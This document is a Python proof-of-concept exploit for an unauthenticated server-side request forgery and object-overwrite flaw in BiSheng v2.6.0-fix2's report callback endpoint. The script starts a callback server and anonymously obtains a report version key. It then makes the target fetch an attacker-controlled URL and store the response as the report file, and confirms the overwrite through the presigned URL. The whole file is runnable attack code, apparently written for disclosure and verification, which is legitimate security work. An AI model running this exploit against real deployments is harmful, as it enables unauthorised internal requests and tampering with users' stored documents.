#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated report callback SSRF and object overwrite (CWE-918, CVSS 8.2)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib import error, parse, request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:3001").rstrip("/")
CALLBACK_HOST = os.environ.get("BISHENG_CALLBACK_HOST", "host.docker.internal")
CALLBACK_PORT = int(os.environ.get("BISHENG_CALLBACK_PORT", "18099"))
TOKEN = secrets.token_hex(4)
MARKER = "BISHENG_MARKER_" + TOKEN
FLOW_ID = "bisheng_marker_" + TOKEN
MARKER_PATH = "/marker-" + TOKEN
HITS = []
LOCK = threading.Lock()

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        path = self.path.split("?", 1)[0]
        with LOCK:
            HITS.append({"path": path, "ua": self.headers.get("User-Agent", "")})
        if path != MARKER_PATH:
            self.send_response(404)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        body = MARKER.encode("ascii")
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        return

def api_get(path):
    req = request.Request(BASE + path, method="GET")
    try:
        with request.urlopen(req, timeout=60) as resp:
            return resp.status, resp.read()
    except error.HTTPError as exc:
        return exc.code, exc.read()

def api_post(path, payload):
    data = json.dumps(payload).encode("utf-8")
    req = request.Request(BASE + path, data=data, method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        with request.urlopen(req, timeout=120) as resp:
            return resp.status, resp.read()
    except error.HTTPError as exc:
        return exc.code, exc.read()

def as_json(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return {}

def main():
    server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Handler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    time.sleep(0.5)
    callback_url = "http://%s:%d%s" % (CALLBACK_HOST, CALLBACK_PORT, MARKER_PATH)
    print("[*] marker %s serving %r" % (callback_url, MARKER))

    status, raw = api_get("/api/v1/report/report_temp?flow_id=" + parse.quote(FLOW_ID))
    data = as_json(raw).get("data") or {}
    version_key = data.get("version_key") or ""
    print("[A] anonymous report_temp: HTTP %s version_key=%s" % (status, version_key))
    if not version_key:
        print("[!] no version_key; stop")
        return 2

    with LOCK:
        before = len(HITS)
    status, raw = api_post("/api/v1/report/callback",
                           {"status": 2, "url": callback_url, "key": version_key})
    time.sleep(0.5)
    with LOCK:
        hits = HITS[before:]
    print("[B] anonymous callback: HTTP %s body=%s" % (status, raw[:200]))
    print("    marker hits: %s" % json.dumps(hits))

    status, raw = api_get("/api/v1/report/report_temp?flow_id=" + parse.quote(FLOW_ID))
    temp_url = (as_json(raw).get("data") or {}).get("temp_url") or ""
    print("[C] presigned url: %s" % temp_url[:160])
    ok = False
    if temp_url:
        parsed = parse.urlsplit(temp_url)
        fetch_path = parsed.path
        if parsed.query:
            fetch_path += "?" + parsed.query
        status, body = api_get(fetch_path)
        ok = status == 200 and body == MARKER.encode("ascii")
        print("[C] readback: HTTP %s body=%r match=%s" % (status, body[:120], ok))

    with LOCK:
        before = len(HITS)
    status, raw = api_post("/api/v1/report/callback",
                           {"status": 1, "url": callback_url, "key": version_key})
    time.sleep(0.3)
    with LOCK:
        delta = len(HITS) - before
    print("[D] negative status=1: HTTP %s body=%s marker_delta=%d" % (status, raw[:120], delta))

    print("[*] expected: A returns 200 with a version_key; B returns {\"error\":0} and one marker")
    print("    hit with a python-requests User-Agent; C returns 200 and the exact marker body;")
    print("    D makes zero new marker requests and leaves the stored object unchanged.")
    print("[*] cleanup:")
    print("    SQL: DELETE FROM bisheng.t_report WHERE flow_id='%s';" % FLOW_ID)
    print("    MinIO: remove report/%s.docx from the bisheng bucket." % version_key)
    return 0 if ok else 1

if __name__ == "__main__":
    sys.exit(main())
